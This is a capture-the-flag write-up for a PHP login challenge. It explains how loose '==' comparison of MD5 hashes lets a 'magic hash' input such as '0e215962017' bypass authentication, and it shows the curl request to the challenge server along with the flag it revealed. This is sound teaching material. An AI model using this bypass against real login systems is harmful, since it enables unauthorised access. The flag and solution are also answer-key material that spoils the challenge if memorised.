# Php Login (Web) — Write-up

**Category:** Web  
**Points:** 200  
**Solves:** 0 (at time of solving)  
**Flag:** `Shaastra{w0w_u_g03_y03r_a45w3r}`

## Challenge Description

> SHAASTRA LEGACY VAULT — Authentication Node v0.9.4. The system status banner brags that encryption is MD5. Maybe that's not just a joke.  
> http://34.14.161.157:8084  
> Flag format: `Shaastra{...}`

## Reconnaissance

The page is a simple login form asking for an “Administrator Password”.

HTML source contains a useful developer comment:

```html
<!-- Dev Note: The system hash is currently set to figure it out. Need to update to bcrypt soon. -->
SYSTEM STATUS: ONLINE | ENCRYPTION: MD5 (DEPRECATED)
```

Server headers reveal:

```
X-Powered-By: PHP/8.6.1
```

Submitting a wrong password yields:

```
Access Denied! Incorrect password.
```

## Vulnerability

PHP is still using the classic loose comparison (`==`) between `md5($password)` and a stored “hash”.

When the stored value looks like scientific notation (starts with `0e` followed only by digits), PHP type-juggles both sides to the number `0`:

```php
md5($input) == "0e..."   // both become 0 → true
```

These are known as **magic hashes**.

A well-known plaintext that produces such an MD5 is:

```
0e215962017
```

(Its MD5 also begins with `0e` and contains only digits.)

## Exploitation

```bash
curl -s -X POST http://34.14.161.157:8084/ \
  --data-urlencode 'password=0e215962017'
```

Response contains:

```html
<div class="alert alert-success ...">
  Access Granted! Welcome back. Flag: Shaastra{w0w_u_g03_y03r_a45w3r}
</div>
```

## Flag

```
Shaastra{w0w_u_g03_y03r_a45w3r}
```

## Notes

- Array injection (`password[]=...`) triggers a TypeError in `md5()` (visible in the error message) but is not needed for the solve.
- The comment “the system hash is currently set to figure it out” is a red herring; the actual stored value is a magic hash, not the literal string.
